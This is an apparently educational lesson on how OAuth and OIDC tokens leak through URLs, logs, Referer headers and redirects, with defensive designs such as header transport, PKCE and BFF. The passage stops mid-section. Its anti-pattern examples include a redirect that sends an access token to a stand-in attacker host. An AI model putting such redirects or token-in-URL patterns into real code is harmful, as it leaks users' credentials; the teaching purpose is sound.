# Token Leakage via URLs

## Learning Objectives

The **SECURITY_TOKEN_SECURITY_FUNDAMENTALS** module covers the trust model and secure token lifecycle: distinguishing JWTs, opaque tokens, access tokens, and refresh tokens in authentication, authorization, and OAuth 2.0/OIDC; issuing, validating claims, scopes, and audiences; storage, revocation, and preventing token theft or replay. Within the **Threats** chapter, the **"Token Leakage via URLs"** lesson focuses on a very practical leakage vector: **placing credentials in a URL sends them through many components never designed to keep secrets**.

After this lesson, you will be able to:

- Distinguish **query**, **fragment**, **path**, **redirect Location**, **Referer**, and HTTP body/headers along a URL's journey.
- Explain why **Bearer access tokens, refresh tokens, ID Tokens, and authorization codes** have different sensitivity levels and transport rules, rather than treating them all alike because they are "JWT-like strings."
- Describe how tokens leak via browser history, link copying/sharing, gateway/CDN/access logs, APM, analytics, referrer headers, extensions, screenshots, and link previews.
- Understand why **RFC 6750** prefers sending OAuth Bearer access tokens in the `Authorization` header rather than URI queries, the limitations of fragments, and the legacy OIDC implicit flow.
- Apply **Authorization Code + PKCE (`S256`)**, `state`, redirect URI validation, open redirect controls, and safe callback handling per OAuth Security BCP.
- Design **BFF/HttpOnly session cookies** or JavaScript clients calling APIs with headers, using `Referrer-Policy`, `Cache-Control`, CSP, and log redaction within their actual limits.
- Distinguish **purpose-specific link tokens** (password reset/invitation/magic link) from OAuth ATs/RTs; when a link-token is unavoidable, apply short TTLs, single use, narrow scope, and anti-scanner/pre-fetcher protections.
- Build a threat model, incident response playbook, test matrix, and checklist to avoid **turning URLs into credential storage**.

> **Core principle:** **Never place an OAuth access token or refresh token in a URL query, path, fragment, or redirect Location** when a standardized, safer transport exists. For Bearer API requests, use **`Authorization: Bearer <token>` over HTTPS**. A URL containing a secret can be recorded and shared across systems outside the trust boundary of the Authorization Server/Resource Server.

## 1. What Is "Token Leakage via URLs"?

**Token leakage** occurs when a token or related credential is copied out of the components authorized to hold it. **Leakage via URL** happens when a token appears in the request target, the URL displayed in the browser, a redirect URL, or a shared link, causing the credential to pass through components that observe URLs:

```text
https://api.example.com/orders?access_token=eyJ...
                              └──────────────┘
                              Bearer credential in query
```

Anyone who obtains a Bearer AT that still satisfies the RS's conditions can attempt to call APIs as the subject the token represents. **The danger is not that a JWT's payload can be read**—even an opaque AT can be abused if an attacker obtains the string. The root risk is that **the credential appears in places where it is far easier to record or observe**.

### 1.1. Which Components Does a URL Pass Through?

```mermaid
flowchart LR
    U["Browser / API Client"] -->|"GET /orders?access_token=..."| G["Gateway / CDN / WAF"]
    G --> L["Reverse Proxy / Load Balancer"]
    L --> RS["Resource Server"]
    G -.-> LG["Access Logs / APM / Tracing"]
    L -.-> LG
    RS -.-> LG
    U -.-> BH["Browser history / Clipboard<br/>extensions / screenshots"]
    U -.-> R["Navigation / Referer<br/>analytics / link preview"]
    LG -.-> X["Personnel, tools,<br/>third parties outside trust boundary"]
    BH -.-> X
    R -.-> X
```

The diagram lists **places where a URL can be observed**; it does not claim every request leaks to all of them. For instance, the browser `Referer` depends on the referrer policy, HTTPS, navigation type, and other protections; **not every cross-origin navigation sends the full query**.

### 1.2. Illustrative Case

```http
GET /api/orders?access_token=<bearer-access-token> HTTP/1.1
Host: api.example.com
```

If a reverse proxy logs the full request target:

```text
2027-03-10T10:01:00Z GET /api/orders?access_token=<bearer-access-token> 200
```

Log readers, centralized analytics tools, or an attacker who gains log access can extract that string. The fact that the server successfully handles the request does not make this transport method safe.

**The right way with a Bearer access token:**

```http
GET /api/orders HTTP/1.1
Host: api.example.com
Authorization: Bearer <access-token>
Accept: application/json
```

The `Authorization` header is also **a credential that must be protected**: TLS, log redaction, proxy header handling, and endpoint authorization are still mandatory. The advantage is that the token stays out of the URL—which routinely shows up in browser history, navigation, access logs, and link-sharing tools.

## 2. Parts of a URL and Their Different Exposure Levels

An illustrative URL:

```text
https://portal.example.com/callback/path?code=K&state=S#id_token=J
│────── scheme/host ─────────││─── path ──││─ query ──││─ fragment ─│
```

| Part | Sent in the HTTP request target to the server? | Risk when containing a credential |
| --- | --- | --- |
| **Path** (`/token/<secret>`) | Yes. | Proxy/CDN logs, route metrics, tracing, server logs, redirects, browser history. |
| **Query** (`?access_token=...`) | Yes. | Similar to path, plus it can appear in referrer/navigation, analytics, and cache keys. |
| **Fragment** (`#access_token=...`) | **Normally not sent to the HTTP server** in the request target. | Still appears in the browser address bar; same-page JS, XSS, extensions, browser history, and link copying can capture it. |
| **Redirect `Location` header** | It is the URL the server directs the browser to visit. | Browser/history/response header logs, redirect chains, unintended destinations. |
| **`Referer` request header** | Browser may send on navigation/fetch depending on policy. | Can leak the source URL (with or without query) to the endpoint receiving the referrer. |
| **`Authorization` request header** | Sent to the endpoint over the established HTTP connection. | Standard location for Bearer; still requires TLS, header redaction, and no arbitrary forwarding. |
| **HTTPS POST body** | Sent in the body to the target endpoint. | Used for token endpoint and revocation per protocol; still needs protection against logs/tracing/body capture. |

**Note on `Referer`:** fragments are **not included in `Referer`** under standard browser behavior. Query/path may be included **depending on `Referrer-Policy` and context**. Do not rely on "fragments do not go over the wire" to conclude that fragments are safe secret storage.

### 2.1. Query String

```text
https://api.example.com/orders?access_token=<AT>
https://portal.example.com/open?refresh_token=<RT>
https://files.example.com/download?jwt=<JWT>
```

These URLs are **anti-patterns** for OAuth bearer credentials. Even if a developer names the parameter `jwt` or `session_key` instead of `access_token`, the risk does not change if the parameter is a token granting access.

### 2.2. Path Parameters and Route Parameters

```text
https://api.example.com/session/<bearer-secret>/orders
```

Moving a secret from the query string into the path **does not solve leakage**: the path is still received by servers/proxies, can become a route tag, and appears in access logs, traces, and shared URLs.

### 2.3. Fragments and the Security Misconception

```text
https://app.example.com/callback#access_token=<AT>&token_type=Bearer
```

The fragment is not sent as part of the request target to the web server. However, the page at `app.example.com` can access `location.hash`; XSS JavaScript, third-party scripts running in the same origin, extensions, or anyone receiving a copied URL can extract the token.

**Client-side cleanup via `history.replaceState` reduces traces in the address bar/history after page load, but cannot rescue a token already captured beforehand.** Do not use fragments to evade token-protection requirements.

### 2.4. What Does HTTPS Protect?

HTTPS protects requests/responses **in transit over TLS between connection endpoints**. It **does not prevent**:

- Proxies/gateways/CDNs at TLS termination from seeing the full URL.
- Servers or APMs from writing the request target into logs.
- Browsers/extensions from seeing the URL in the address bar or history.
- Users from copying links, sending screenshots, or sharing URLs with link preview services.
- Same-origin scripts via XSS from reading the URL before the token is cleared.

Therefore, **`https://...?...token=...` is not automatically safe just because the URL uses HTTPS**.

## 3. Credential Classification: AT, RT, ID Token, and Authorization Code

| Credential | Purpose and Permitted Usage | If Placed in a URL? |
| --- | --- | --- |
| **OAuth access token (AT)** | Client sends to a **Resource Server matching the audience** via Bearer header or an appropriate sender-constrained scheme. | Can be used directly at the RS within its validity window. Should not be in a URL. |
| **OAuth refresh token (RT)** | Client sends **to the AS token endpoint** under the `refresh_token` grant to obtain a new AT. | Severe risk: enables minting new ATs; never place in URLs, referrers, or analytics. |
| **OIDC ID Token** | OIDC RP verifies user authentication, issuer, audience matching the client, signature, and nonce/timestamps. | Leaks identity claims/PII and can cause replay/token confusion in weak clients; do not use as an API AT. |
| **Authorization code** | Returned by OP/AS over the front-channel in Code Flow; RP exchanges the code at the token endpoint **once** with PKCE/client binding. | Still sensitive; can leak via callback query/logs/referrer; **distinct from an AT**, with exploitation constrained by code binding/PKCE/TTL. |
| **`state` / `nonce`** | Binds transactions/callbacks and ID Tokens to requests. | Not a Bearer AT, but still sensitive anti-CSRF/replay values; do not log freely or embed PII. |
| **Session cookie** | Browser sends to RP/BFF per cookie scope and policy. | Never put a session ID in a URL; use `Secure`/`HttpOnly`/`SameSite` cookies and a session store. |
| **Link-specific one-time token** | E.g., password reset, invitation, or email verification issued by a service for a specific task. | May have to exist in a link; requires its own threat model (Section 11), **do not treat it as an OAuth access token**. |

### 3.1. JWT Is Only a Format

A three-part `header.payload.signature` string that looks like a JWT is not enough to determine what kind of token it is or which APIs it can access. An OAuth AT can be a JWT or opaque; an ID Token is typically a JWT. The RS must verify **token purpose/type, `iss`, `aud`, `exp`/`nbf`, signature or introspection, scope, and object permissions**, rather than treating "decodable string" as proof of authorization.

**Leakage depends on the usability of the credential**, not its filename or readability. An opaque AT whose payload cannot be read can still be replayed if it is a Bearer token and remains valid.

### 3.2. Access Tokens and Refresh Tokens Are Not Interchangeable

```text
Client -> Orders API:
  Authorization: Bearer <access_token>

Client -> AS /token:
  POST application/x-www-form-urlencoded
  grant_type=refresh_token&refresh_token=<refresh_token>
```

**Never send an RT to a Resource Server**, never allow an RS to accept an ID Token as an AT, and never allow a client to use an AT as an RT at the token endpoint. When designing away URL leakage, first identify the **token type** and **trust boundary**.

## 4. Threat Model: Who Can Capture a Token from a URL?

### 4.1. Observation Surfaces

| Surface | Leakage Path | Who Can See It Depending on Configuration? |
| --- | --- | --- |
| **Browser history/bookmarks** | URLs containing tokens are saved or synced to history. | Other users on the machine, synced browser profiles, authorized support/infrastructure software. |
| **Reverse proxy/CDN/WAF logs** | Request target includes path/query. | SRE/support/security tooling, vendor log storage, or attackers with log access. |
| **APM/tracing/errors** | URL is attached to trace spans, exceptions, and telemetry. | Operations teams and third-party observability platforms. |
| **Referrer during navigation** | Source URL with query is sent depending on `Referrer-Policy`/context. | Navigation destination, same-origin services, or third parties if policy permits. |
| **Analytics/SDK/3rd-party scripts** | Scripts read `location.href` and emit events. | SDK/analytics vendors and any actor with access to that data. |
| **Copy/paste/screenshots/QR** | Humans inadvertently send the full URL. | Chat/email/support/tickets, URL preview services, and recipients. |
| **Browser extensions/XSS** | Scripts observe `location`, history, or callback state. | Extensions with sufficient permissions, injected scripts, or malicious dependencies. |
| **Caches** | Query/path appears in cache keys/logs or token-bearing responses are cached. | Edge caches/operators; not all caches include queries or payloads. |
| **Open redirects** | Client/AS passes a credential-bearing URL through an attacker-controlled destination. | Redirect target, attacker's servers, and logging pipelines. |

**No single defense blocks all of the above paths.** For example, `Referrer-Policy` does not remove edge logs; `Cache-Control` does not erase browser history; `history.replaceState` does not turn an OAuth AT query into a standard transport method.

### 4.2. Trust Boundaries

```mermaid
flowchart TB
    C["OAuth Client / Browser"] -->|"Bearer header over HTTPS"| RS["Resource Server"]
    C -->|"RT in /token body over HTTPS"| AS["Authorization Server"]
    C -.->|"Anti-pattern: token in URL"| URL["URL containing credential"]
    URL --> EDGE["CDN, proxy, gateway"]
    URL --> BROWSER["History, bookmark, share"]
    URL --> SCRIPTS["Analytics / XSS / extensions"]
    URL --> REDIR["Redirect / Referrer"]
    EDGE --> LEAK["Storage / recipients outside trust boundary"]
    BROWSER --> LEAK
    SCRIPTS --> LEAK
    REDIR --> LEAK
    LEAK --> ATK["Attacker attempts token replay<br/>at matching RS or AS"]
```

When a token is exposed, an attacker **is not guaranteed to succeed**: the token may have expired or been revoked, have the wrong audience, lack scopes, or be bound by DPoP/mTLS. However, a system must never rely on such fortunate conditions to justify putting credentials in URLs.

### 4.3. Analyzing "Exploitability"

Ask in order:

1. **What token is it?** AT, RT, ID Token, code, session token, or one-time link token?
2. **Who is authorized to hold it?** Browser JS, backend BFF, AS, RS, or the user receiving a link?
3. **Which URL was it placed in?** Query/path/fragment, redirect chain, OAuth callback, or shared link?
4. **Who observed the URL?** Gateway, logs, analytics, cross-origin navigation, extensions, or tickets?
5. **Can it be exchanged for another credential?** An RT can mint ATs; a code requires PKCE/client binding; a Bearer AT can call APIs.
6. **What limits its use?** Issuer/audience/scope/TTL, sender constraints, rate limits, revocation, or session state?
7. **Detection and mitigation?** Traces/correlation, revocation/rotation, cache invalidation, log purging, incident response.

Severity is determined by **actual permissions and usability window**, not merely whether a URL contains a parameter named `token`.

## 5. Leakage via `Referer` and Navigation

`Referer` (the historical header spelled with a single `r`) can inform the request destination of the source page from which the browser is navigating or embedding resources.

### 5.1. Same-Origin Simulation

Suppose an application accidentally exposes:

```text
https://portal.example.com/dashboard?access_token=<AT>
```

The user clicks a link to another **same-origin** page:

```http
GET /help HTTP/1.1
Host: portal.example.com
Referer: https://portal.example.com/dashboard?access_token=<AT>
```

Under commonly used referrer policies, the browser can send the **full source URL on same-origin requests** (excluding the fragment). Thus, the AT can enter the access logs of `/help`, another sub-application on the same origin, APM, or a request analytics pipeline outside the API token's trust boundary.

### 5.2. Navigating to Third Parties

If a user opens `https://analytics.example.net/` from a source page containing a token, whether the browser sends the full source URL or only the origin depends on **`Referrer-Policy`**, HTTPS context, and browser behavior. For example:

- Under the modern default **`strict-origin-when-cross-origin`**, cross-origin HTTPS→HTTPS typically sends only the **origin** rather than path/query; an HTTPS→HTTP downgrade normally **sends no referrer**.
- Under permissive policies such as **`unsafe-url`**, the browser can send path/query on cross-origin requests, leaking the token (fragments still do not travel in `Referer`).
- Under **`no-referrer`**, the browser sends no `Referer` from the response/page applying that policy.
- Under **`same-origin`**, the browser may send a referrer on the same origin but not to different origins.

**Therefore, it is inaccurate to claim every cross-origin request leaks the entire query string**, yet it is **unsafe to rely on browser defaults** to justify keeping Bearer tokens in URLs. URLs leak through many non-Referer channels.

### 5.3. Recommended Policy on Sensitive Callbacks/Entrypoints

```http
Referrer-Policy: no-referrer
Cache-Control: no-store
Pragma: no-cache
```

`Referrer-Policy: no-referrer` reduces transmission of the source URL via `Referer` from that document/response. `Cache-Control: no-store` reduces **response** storage in compliant caches; it does not remove URLs from browser history, server logs, or analytics already received earlier. `Pragma` is a historical compatibility header and should not be treated as a substitute for modern cache directives.

**The fundamental defense remains never putting credentials into URLs in the first place.** Even with `no-referrer`, a URL containing an AT can still sit in browser history, proxy logs, shared links, or running scripts.

### 5.4. HTML and DOM Create Other Leakage Paths

Beyond `Referer`, JavaScript code may explicitly send `location.href` into telemetry:

```javascript
// ANTI-PATTERN: pushes the current URL — which may contain credentials — into analytics.
analytics.track("page_view", {
  page_url: window.location.href
});
```

If the URL has `access_token`/`code`/`state`, this can turn analytics events into storage for credentials or transaction values. **Redact before calling analytics**, and better yet, send only a route template/path containing no secrets. Do not just put a regex filter on the analytics dashboard, because the token may already have been recorded in ingestion, transit, or backups.

## 6. Leakage via Logs, Proxies, APM, and Caches

### 6.1. Access Logs Are an Often-Overlooked Leak Vector

Many web servers/proxies are configured to log the full request line or URL:

```text
"GET /orders?access_token=<AT> HTTP/1.1" 200
"GET /callback?code=<authorization-code>&state=<state> HTTP/1.1" 302
```

Both URLs carry **sensitive yet distinct** values. The AT can call APIs directly; the code is a one-time credential to be exchanged at the token endpoint with PKCE/client binding. Neither belongs in broadly accessible logs.

### 6.2. Where Redaction Is Needed

| System | Fields to Inspect | Mitigation |
| --- | --- | --- |
| **CDN/Edge/WAF** | Request URI, query, response `Location`, blocked request samples. | Reject AT queries; query allowlist/redaction before logging/export. |
| **Load balancer/reverse proxy** | `$request_uri` or request line, HTTP 3xx headers. | Log route template or filtered path; strip tokens/codes from log fields. |
| **API application** | HTTP request URL, exception messages, span attributes, structured logging. | Header redaction, query redaction, parameter allowlist, restrict body capture. |
| **APM/tracing/error reporting** | `http.url`, `url.full` or equivalent, links to failed requests. | Emit sanitized URLs; never insert tokens into spans/events. |
| **Analytics/browser SDK** | `location.href`, search/hash, click events. | Track credential-free route/templates; audit third-party SDKs. |
| **Support/CI/testing** | Curl commands, HAR files, screenshots, copied links. | Use dummy tokens and redact before sharing; enforce appropriate TTL/retention. |
| **Caches** | Query/path cache keys, response headers/body. | Avoid URL tokens; apply proper cache policies for sensitive responses; do not rely on cache keys for security. |

**Do not filter only on the name `access_token`.** A system may use `token`, `jwt`, `credential`, `sid`, or a custom parameter, or embed a secret in `/path/<secret>` or `Location`. Combine **blocking flawed architectural patterns**, route/parameter allowlists, regex/masking tests, and log access controls.

### 6.3. Do Not Log Raw `Authorization` Headers as a "Fix" for Query Leakage

Moving a token from the query string to a header **follows the standard**, but if APM captures all headers, the token still leaks. You need:

```text
Authorization: [REDACTED]
Cookie: [REDACTED]
Set-Cookie: [REDACTED]
refresh_token: [REDACTED]
client_secret: [REDACTED]
code_verifier: [REDACTED]
```

Perform redaction at the **log generation source** and restrict log access/retention; do not wait for a SIEM tool to scrub at the end of the pipeline because raw copies may already reside in multiple places.

### 6.4. CDN/Cache Keys Do Not Make Query Tokens Safe

A CDN may either ignore or include query strings in its cache key; both carry distinct risks:

- **Ignoring query:** if a personalized API is misconfigured for caching, one user's response can be served to another user.
- **Including query:** secrets can persist in cache metadata, logs, metrics, and dashboards.
- **Caching responses with ATs in URLs:** can expose data and tokens when header configurations are wrong.

For Bearer APIs serving private data, apply strict cache policies aligned with RFC 9111 and your architecture, typically **`Cache-Control: private, no-store`** or `no-store` where required; do not rely solely on `Vary: Authorization` if the caching layer is uncontrolled.

## 7. RFC 6750: Why Shouldn't Bearer Tokens Be in URI Queries?

**RFC 6750 — OAuth 2.0 Bearer Token Usage** describes how to present Bearer tokens to a Resource Server. The generally preferred method is:

```http
GET /orders HTTP/1.1
Host: api.example.com
Authorization: Bearer <access-token>
```

RFC 6750 also defines a **form-encoded body parameter** under restricted conditions and a **URI query parameter** for compatibility when other methods cannot be used. However, the **URI query method is not recommended**, because tokens are far more likely to be logged/recorded and exposed to the leakage paths described above.

### 7.1. Why Not Use `?access_token=`?

```http
GET /orders?access_token=<AT> HTTP/1.1
Host: api.example.com
```

Problems:

- The request target contains the token, increasing the chance it appears in access logs and observability systems.
- It can be saved in browser history/bookmarks or copied/pasted as a URL.
- It can propagate via referrer in some contexts, redirects, or embedded resources when configurations are unsafe.
- URLs are fundamentally identifiers for caching/analytics/tracing, not secret containers.
- Changing logging policy on *one* proxy does not ensure all proxies, browsers, SDKs, and external services are safe.

**Note on the RFC:** do not state that RFC 6750 "never defines URI query"—it **does define the `access_token` query method** while **advising against its use**, and modern OAuth Security Best Current Practice further reinforces keeping tokens out of URLs.

### 7.2. Sending Tokens from a JavaScript Client

```javascript
// Illustrative example. accessToken must be issued via a valid OAuth flow.
async function loadOrders(accessToken) {
  const response = await fetch("https://api.example.com/orders", {
    method: "GET",
    headers: {
      "Authorization": "Bearer " + accessToken,
      "Accept": "application/json"
    },
    credentials: "omit"
  });

  if (!response.ok) {
    throw new Error("Orders request failed");
  }
  return response.json();
}
```

**Never place** `?access_token=...` in the URL in the snippet above. For cross-origin requests, the browser may trigger a CORS preflight due to the custom `Authorization` header; **CORS is a browser response-sharing rule and does not replace token verification/authorization on the API**. `credentials: "omit"` is only an example when the API uses Bearer tokens and needs no cookies; do not apply it blindly to BFF/session architectures.

### 7.3. Is an HTTP POST Body Better Than Query?

For **Bearer APIs**, prefer the `Authorization` header. Using `access_token` as a form body parameter has narrow scope/conditions under RFC 6750; do not mix it with `Authorization` on the same request and do not arbitrarily switch from header to body.

For the **OAuth token endpoint**:

```http
POST /oauth2/token HTTP/1.1
Host: identity.example.com
Content-Type: application/x-www-form-urlencoded

grant_type=refresh_token&refresh_token=<refresh-token>
```

An RT belongs in the **AS token endpoint request body**, not in a URL/GET request. The body still requires HTTPS and protection against request-body capture in proxies/APM. **Never send an RT in `Authorization: Bearer` to the Orders API.**

### 7.4. Server-Side Java Client

```java
// Illustrative Java 17+ HttpClient example: never put the token in the query.
HttpRequest request = HttpRequest.newBuilder()
    .uri(URI.create("https://api.example.com/orders"))
    .header("Authorization", "Bearer " + accessToken)
    .header("Accept", "application/json")
    .GET()
    .build();

HttpResponse<String> response = client.send(
    request,
    HttpResponse.BodyHandlers.ofString()
);
```

**Never log `request.headers()` directly** when it contains `Authorization`. `accessToken` must come from token management that verifies issuer/audience/scope and adheres to storage policies; the HTTP call itself does not validate the token.

## 8. OAuth/OIDC Authorization Code Flow: Callbacks Still Have `code` in the URL

A common point of confusion: this lesson instructs **never putting access tokens/refresh tokens in URLs**, yet the standard OAuth **Authorization Code Flow** puts **`code`/`state` in the callback query**. This is **a different credential**, intentionally designed by the protocol for the front-channel with dedicated controls.

### 8.1. Recommended Flow with PKCE

```mermaid
sequenceDiagram
    autonumber
    actor U as User
    participant B as Browser
    participant RP as OIDC Client / BFF
    participant OP as Authorization Server / OP
    participant RS as Orders API
    U->>RP: Choose sign in
    RP->>RP: Generate state, code_verifier,<br/>S256 challenge, nonce if needed
    RP-->>B: Redirect to /authorize
    B->>OP: response_type=code, scope=openid,...
    OP->>OP: Authenticate user and consent
    OP-->>B: 302 /callback?code=K&state=S
    B->>RP: GET callback code K and state S
    RP->>RP: Verify state/session, expected issuer
    RP->>OP: POST /token code=K + PKCE verifier<br/>client auth if confidential
    OP->>OP: Validate one-time code, redirect,<br/>client, PKCE, lifetime
    OP-->>RP: ID Token + Access Token (+ RT per policy)
    RP->>RP: Verify ID Token, establish session<br/>store AT/RT in token vault
    RP-->>B: Set-Cookie HttpOnly session, clean redirect
    RP->>RS: Authorization: Bearer AT
```

**An authorization code differs from an access token:**

- A code can only be exchanged once, is short-lived, and is bound to the exact client/redirect URI and PKCE verifier.
- An access token is a credential for Resource Servers and can be accepted across many API requests until it expires or is revoked.
- An RT is used to mint new ATs; it **never appears at the callback** and must not be placed on the front-channel.
- `state` binds the callback to the right browser/transaction, mitigating login CSRF; in multi-AS integrations, issuer binding/mix-up defenses are also required.
- In OIDC, the RP must verify ID Token `iss`/`aud`/`exp`/`nonce` (when applicable), signature/alg, and policy before treating the user as logged in.

### 8.2. Callback Queries Are Still Sensitive Data

```text
https://portal.example.com/callback?code=<authorization-code>&state=<state>
```

Even though this is the standard flow, **it does not mean `code` or `state` may be logged freely**:

- The callback returns **`Referrer-Policy: no-referrer`** and an appropriate cache policy.
- Prevent callback pages from loading **third-party analytics/scripts/images** before processing the code/transaction.
- Redact `code`/`state` at reverse proxies, APM, access logs, crash reports, and support tools.
- After processing the callback, **redirect to a clean URL** without `code`/`state`. In an SPA, `history.replaceState` can clean the address bar early, provided the transaction is safely handled/stored and it is not treated as the sole defense.
- Prevent open redirects from forwarding the browser to an attacker-controlled `redirect_uri`.

### 8.3. What Risk Does PKCE Mitigate?

If code K leaks from the callback URL, an attacker cannot easily exchange K for tokens because the token endpoint checks the transaction's secret **`code_verifier`** against `code_challenge=S256`. However:

- PKCE does not help if an attacker obtains **both the code and the verifier** from the same runtime or logs.
- PKCE does not protect **ATs/RTs after they are issued**.
- PKCE does not replace `state`, issuer binding, redirect URI validation, or XSS protection.
- Do not use `code_challenge_method=plain` as an "optimization"; use `S256` per best practice.
- Once exchanged, an authorization code must never be exchangeable again; code interception/reuse must be detected and handled safely.

**Thus, Code + PKCE is designed to mitigate front-channel credential leakage**, not a justification for putting Bearer ATs directly into URLs.

## 9. Redirect URIs, Open Redirects, and Token/Code Substitution

Putting tokens in URLs becomes even more dangerous when applications expose **redirect** routes. A seemingly UX-oriented `next`/`returnUrl` parameter can send users or authorization responses to an attacker's domain.

### 9.1. Anti-Pattern: Redirect URL Carrying an AT

```http
HTTP/1.1 302 Found
Location: https://tracker.attacker.example/collect?access_token=<AT>
```

When the browser follows the redirect, the destination URL is sent to the attacker's system. No `Referrer-Policy` removes an AT from the **destination URL itself**: it is the request target of the new request.

**Never attach tokens to redirect URIs**, even for same-origin redirects to the next page. The token can continue through a redirect chain and be logged at every hop.

### 9.2. Open Redirects Can Turn Clean URLs into Risks

Suppose an application has an endpoint:

```text
GET https://portal.example.com/redirect?next=<user-controlled-url>
```

If the server redirects arbitrarily to `next`, an attacker can use the client's domain as a **relay station** in an attack or social engineering campaign. This is especially dangerous when an AS accepts overly broad redirect URIs, wildcards, or fails to exact-match registered URIs.

Mitigations:

- **The AS must validate exact redirect URIs** per registration/profile, rejecting arbitrary query-supplied external callbacks.
- **Block open redirects** on callbacks/return URLs: allow only validated internal relative paths, rejecting scheme-relative URLs like `//evil.example` or URLs with username/host tricks.
- **Never use unverified `redirect_uri`, `post_logout_redirect_uri`, or `returnUrl`** as destinations for `code`, ATs, or ID Tokens.
- Configure `response_type=code` + PKCE instead of front-channel implicit tokens; client/redirect/issuer binding remains mandatory.
- When multiple OPs exist, store the expected issuer in the transaction and apply **AS mix-up defenses** (such as RFC 9207 where supported).

### 9.3. OAuth Responses Should Not Pass Through Tracking Services

A broken chain:

```text
AS -> https://analytics.example.net/callback?code=K&state=S
   -> https://portal.example.com/callback?code=K&state=S
```

The tracking endpoint has already received the authorization code and state. **PKCE protects the code from unauthorized exchange when the verifier is unexposed**, but the authorization response has still crossed outside the intended client/AS boundary. Callbacks must point directly to the **exact registered URI**, without passing through uncontrolled redirects or tracking.

### 9.4. Response Modes and Legacy Flows

| OIDC/OAuth Response | Front-Channel Data | Leakage Notes |
| --- | --- | --- |
| **Authorization Code, `response_type=code`** | `code`, `state`, or error in query/form post per profile. | Code is still sensitive; require PKCE, `state`, one-time use, redirect URI validation, and log redaction. |
| **Legacy Implicit `response_type=token` / OIDC `id_token token`** | Access token/ID Token can appear in the fragment. | Avoid for new applications; JS/XSS/history/extensions can observe the fragment. |
| **OIDC hybrid** | May expose code/ID Token/AT on the front-channel depending on response type. | Must validate `nonce` and hash bindings `c_hash`/`at_hash` when required; do not choose merely to save a token endpoint call. |
| **`response_mode=form_post`** | OP returns a form POST to the callback when supported by profile. | Keeps credentials out of URL query/fragment architecturally, though bodies can still be logged; requires state/session binding and callback protection. |
| **JARM (JWT Secured Authorization Response Mode)** | Authorization response is signed/packaged per profile. | Protects integrity/authenticity of the response; **does not replace** URL protection if the response JWT carries sensitive data inside a URI. |

Extended profiles must be **mutually supported and properly configured on both AS and client**; do not switch arbitrarily to `form_post`/JARM if SDKs/registrations do not support them. The default recommendation for new designs remains **Authorization Code + PKCE**.

## 10. BFF Architecture: Keep AT/RT Out of Browser Management

**Backend for Frontend (BFF)** is an architecture choice that shrinks token exposure in the browser: the BFF manages OAuth ATs/RTs server-side, while the browser holds only a **session reference**.

### 10.1. BFF Flow

```mermaid
sequenceDiagram
    autonumber
    actor U as User
    participant BR as Browser
    participant BFF as Backend for Frontend
    participant AS as AS / OP
    participant RS as Resource Server
    U->>BR: Sign in
    BR->>BFF: GET /login
    BFF->>AS: OAuth Code + PKCE via browser redirect
    AS-->>BR: RP callback code/state
    BR->>BFF: GET /callback?code=...&state=...
    BFF->>AS: POST /token, code + verifier
    AS-->>BFF: ID Token + AT (+ RT per policy)
    BFF->>BFF: Verify ID Token, store in token vault
    BFF-->>BR: HttpOnly session cookie<br/>redirect to clean URL
    BR->>BFF: GET /api/orders + session cookie
    BFF->>RS: Authorization: Bearer AT
    RS-->>BFF: Orders data
    BFF-->>BR: JSON without AT/RT
```

**An important nuance:** the OAuth callback `code`/`state` still passes through the URL in Code Flow and must be protected. A BFF **does not eliminate every sensitive URL**, but it removes **Bearer ATs/RTs** from browser JavaScript, URLs, and JS-initiated API requests.

### 10.2. Illustrative BFF Session Cookie

```http
Set-Cookie: __Host-portal-session=<opaque-session-id>; Path=/; Secure; HttpOnly; SameSite=Lax
Cache-Control: no-store
```

- `Secure`: enforces HTTPS as required by the cookie attribute.
- `HttpOnly`: JS cannot read the cookie value, closing one XSS session-ID theft path; **does not prevent XSS from using the active session to send requests**.
- `SameSite`: mitigates some CSRF; state-changing endpoints still need CSRF/Origin protection.
- `__Host-`: cookie has no `Domain`, uses `Path=/`, and requires `Secure` in supporting browsers.
- The session ID must be **managed server-side**, rotated after login/privilege elevation, and invalidated on logout. Never replace ATs/RTs with a session token stuffed into a URL.

### 10.3. Browser Calls BFF Without Tokens in Query or Header

```javascript
async function loadOrdersFromBff() {
  const response = await fetch("/api/orders", {
    method: "GET",
    credentials: "same-origin",
    headers: { "Accept": "application/json" }
  });
  if (!response.ok) throw new Error("Orders request failed");
  return response.json();
}
```

Browser requests carry the cookie matching its scope; the BFF calls the RS with the AT in the `Authorization` header over backend connections. **Do not use cookies to call a cross-origin RS directly unless the architecture intentionally supports it** and has appropriate CORS/CSRF/session design.

### 10.4. What a BFF Still Must Protect

- XSS/session riding: injected scripts can call BFF APIs while the user is logged in.
- CSRF on state-changing endpoints, including login/logout where risks exist.
- Backend token vault: secret manager, encryption/IAM, redaction, and rotation.
- API object-level authorization and tenant boundaries; a BFF does not replace RS authorization.
- OAuth callback logs, redirect URI validation, and `Referrer-Policy`.
- Logout RT family revocation and handling still-valid ATs—not merely clearing cookies.

**A BFF reduces token exposure; it is not a silver bullet against XSS or backend compromise.**

## 11. When a URL **Must Contain a Secret**: Reset Links and Magic Links

Some workflows **other than OAuth Bearer API access** require clickable links carrying codes via email/SMS: password resets, email verification, invitations, or magic-link logins. These are **bearer link tokens** with their own threat model. Never infer from their existence that **putting OAuth access/refresh tokens into URLs is acceptable**.

### 11.1. Task-Scoped Link Token Pattern

```text
https://identity.example.com/reset-password?challenge=<short-lived-one-time-code>
```

This token should:

1. Have a **single purpose** (e.g., confirming a password reset), not an AT capable of calling `/orders`.
2. Have **high entropy** from a CSPRNG, unpredictable from user ID, timestamp, or email.
3. Have a **short lifetime** appropriate for UX and risk, with attempt limits/rate limiting.
4. Be **single-use**, consumed atomically, with protection against concurrent redemption.
5. Be bound to the exact subject/request that created it, and **not sufficient on its own for ultra-sensitive actions** if additional verification is needed.
6. Return `Referrer-Policy: no-referrer`, with a landing page that loads no third-party scripts/tracking prior to redemption.
7. Never log the raw code and never allow link previews/scanners to **trigger sensitive actions** via GET.

### 11.2. Why Email Security Scanners Cause Problems

Many organizations deploy link scanners/preview bots that automatically fetch URLs in emails. If the server consumes a magic link or resets a password on a bare **GET to the URL**:

```text
Email contains /reset?challenge=T
Scanner sends GET /reset?challenge=T
Server consumes T, mutates state / creates session
User clicks the link later -> token already used, or action triggered prematurely
```

Good designs separate **GET to display a landing page** from **POST after intentional user interaction**, verifying context/CSRF/confirmation appropriately. However, scanners can be more sophisticated than simple GET requests, so this is **not an absolute guarantee**; consider additional authentication/MFA or app/device binding depending on risk level.

### 11.3. Cleaning the URL After Receiving the Link

```text
